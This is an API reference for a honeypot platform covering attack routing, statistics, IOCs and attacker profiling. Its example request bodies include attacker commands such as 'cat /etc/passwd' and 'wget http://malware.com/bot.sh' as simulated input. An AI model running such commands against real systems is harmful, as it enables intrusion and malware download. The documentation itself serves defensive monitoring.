# API Reference

## Base URLs

- **Load Balancer:** `http://localhost:8000`
- **Backend API:** `http://localhost:8001`

---

## Load Balancer API (Port 8000)

### Health Check

```http
GET /api/health
```

**Response:**
```json
{
  "status": "healthy",
  "service": "load_balancer",
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### List Honeypot Nodes

```http
GET /api/nodes
```

**Response:**
```json
{
  "nodes": [
    {
      "id": "honeypot-ssh-1",
      "type": "cowrie",
      "protocol": "ssh",
      "host": "honeypot-ssh-1",
      "port": 2222,
      "weight": 1,
      "active_connections": 5,
      "total_served": 1234,
      "healthy": true
    }
  ],
  "count": 4
}
```

---

### Balance Attack (Route to Honeypot)

```http
POST /api/balance
```

**Request Body:**
```json
{
  "source_ip": "192.168.1.100",
  "protocol": "ssh",
  "timestamp": "2024-01-15T10:30:00Z",
  "username": "root",
  "password": "admin123",
  "commands": ["whoami", "cat /etc/passwd"]
}
```

**Response:**
```json
{
  "status": "routed",
  "node_id": "honeypot-ssh-1",
  "event_id": "1705312200000-0",
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Load Balancer Statistics

```http
GET /api/stats
```

**Response:**
```json
{
  "total_attacks_routed": 15847,
  "attacks_per_protocol": {
    "ssh": 10234,
    "http": 5613
  },
  "node_stats": {
    "honeypot-ssh-1": {
      "active_connections": 5,
      "total_served": 5234
    }
  },
  "uptime_seconds": 86400
}
```

---

### Simulate Attack (Testing)

```http
POST /api/simulate-attack
```

**Request Body:**
```json
{
  "source_ip": "10.0.0.50",
  "protocol": "ssh",
  "username": "admin",
  "commands": ["wget http://malware.com/bot.sh"]
}
```

**Response:**
```json
{
  "status": "simulated",
  "node_id": "honeypot-ssh-2",
  "event_id": "1705312200001-0"
}
```

---

## Backend API (Port 8001)

### Health Check

```http
GET /api/health
```

---

### Statistics Overview

```http
GET /api/stats/overview
```

**Response:**
```json
{
  "total_attacks": 15847,
  "unique_ips": 3421,
  "attacks_today": 523,
  "attacks_per_hour": 21.79,
  "active_honeypots": 4,
  "top_protocol": "ssh",
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Honeypot Statistics

```http
GET /api/stats/honeypots
```

**Response:**
```json
{
  "honeypots": [
    {
      "node_id": "honeypot-ssh-1",
      "node_type": "cowrie",
      "protocol": "ssh",
      "total_attacks": 5234,
      "unique_ips": 1234,
      "active_connections": 0,
      "last_attack": "2024-01-15T10:29:00Z"
    }
  ],
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Attack Timeline

```http
GET /api/stats/timeline?hours=24
```

**Query Parameters:**
| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| hours | int | 24 | Hours of history (1-168) |

**Response:**
```json
{
  "timeline": [
    {"timestamp": "2024-01-15T00:00:00", "count": 45},
    {"timestamp": "2024-01-15T01:00:00", "count": 38}
  ],
  "hours": 24,
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Geographic Statistics

```http
GET /api/stats/geo
```

**Response:**
```json
{
  "countries": [
    {"country": "China", "attacks": 4521, "unique_ips": 890},
    {"country": "Russia", "attacks": 3214, "unique_ips": 654}
  ],
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Recent Attacks

```http
GET /api/attacks/recent?limit=50&protocol=ssh
```

**Query Parameters:**
| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| limit | int | 50 | Number of attacks (1-500) |
| protocol | string | null | Filter by protocol |
| node_id | string | null | Filter by honeypot node |

**Response:**
```json
{
  "attacks": [
    {
      "id": "65a4f1234567890abcdef123",
      "timestamp": "2024-01-15T10:29:45Z",
      "source_ip": "192.168.1.100",
      "node_id": "honeypot-ssh-1",
      "protocol": "ssh",
      "username": "root",
      "password": "***REDACTED***",
      "commands": ["whoami", "cat /etc/passwd"],
      "country": "China"
    }
  ],
  "count": 50,
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Attack Detail

```http
GET /api/attacks/{attack_id}
```

**Response:**
```json
{
  "attack": {
    "id": "65a4f1234567890abcdef123",
    "timestamp": "2024-01-15T10:29:45Z",
    "source_ip": "192.168.1.100",
    "node_id": "honeypot-ssh-1",
    "protocol": "ssh",
    "username": "root",
    "password": "***REDACTED***",
    "commands": ["whoami", "cat /etc/passwd"],
    "country": "China",
    "city": "Beijing",
    "asn": "AS4134",
    "session_duration": 45.3,
    "processed_at": "2024-01-15T10:29:46Z"
  }
}
```

---

### Indicators of Compromise (IOCs)

```http
GET /api/iocs?ioc_type=ip&limit=100&min_risk=5.0
```

**Query Parameters:**
| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| ioc_type | string | null | Type: ip, domain, url, hash_md5, hash_sha256 |
| limit | int | 100 | Number of IOCs (1-1000) |
| min_risk | float | 0.0 | Minimum risk score (0-10) |

**Response:**
```json
{
  "iocs": [
    {
      "id": "65a4f1234567890abcdef456",
      "type": "ip",
      "value": "192.168.1.100",
      "first_seen": "2024-01-10T00:00:00Z",
      "last_seen": "2024-01-15T10:00:00Z",
      "count": 156,
      "risk_score": 8.5
    }
  ],
  "count": 100,
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Attack Patterns

```http
GET /api/patterns?pattern_type=brute_force&limit=50
```

**Query Parameters:**
| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| pattern_type | string | null | Type: brute_force, credential_stuffing, suspicious_command |
| limit | int | 50 | Number of patterns (1-200) |

**Response:**
```json
{
  "patterns": [
    {
      "id": "65a4f1234567890abcdef789",
      "pattern_type": "brute_force",
      "description": "Brute-force attack from 192.168.1.100: 234 attempts",
      "indicators": ["192.168.1.100", "root", "admin"],
      "attack_count": 234,
      "first_seen": "2024-01-15T09:00:00Z",
      "risk_level": "high"
    }
  ],
  "count": 50,
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### Top Attacker IPs

```http
GET /api/top-ips?limit=20&period=week
```

**Query Parameters:**
| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| limit | int | 20 | Number of IPs (1-100) |
| period | string | all | Time period: all, day, week, month |

**Response:**
```json
{
  "top_ips": [
    {
      "ip": "192.168.1.100",
      "attack_count": 523,
      "nodes_targeted": 4,
      "protocols": ["ssh", "http"],
      "unique_usernames": 45,
      "first_seen": "2024-01-10T00:00:00Z",
      "last_seen": "2024-01-15T10:00:00Z",
      "country": "China",
      "threat_score": 8.7
    }
  ],
  "count": 20,
  "period": "week",
  "timestamp": "2024-01-15T10:30:00.000000"
}
```

---

### IP Detail

```http
GET /api/ip/{ip_address}
```

**Response:**
```json
{
  "ip_details": {
    "ip": "192.168.1.100",
    "total_attacks": 523,
    "first_seen": "2024-01-10T00:00:00Z",
    "last_seen": "2024-01-15T10:00:00Z",
    "protocols": ["ssh"],
    "nodes_targeted": ["honeypot-ssh-1", "honeypot-ssh-2"],
    "usernames_tried": ["root", "admin", "user"],
    "passwords_tried": ["***REDACTED***"],
    "commands_executed": ["whoami", "uname -a"],
    "country": "China",
    "threat_score": 8.7,
    "threat_details": {
      "attack_score": 3.0,
      "brute_force_score": 1.8,
      "command_score": 1.5,
      "risk_level": "high"
    }
  }
}
```

---

## Error Responses

All endpoints return errors in this format:

```json
{
  "detail": "Error message description"
}
```

**HTTP Status Codes:**
- `200` - Success
- `400` - Bad Request
- `404` - Not Found
- `500` - Internal Server Error
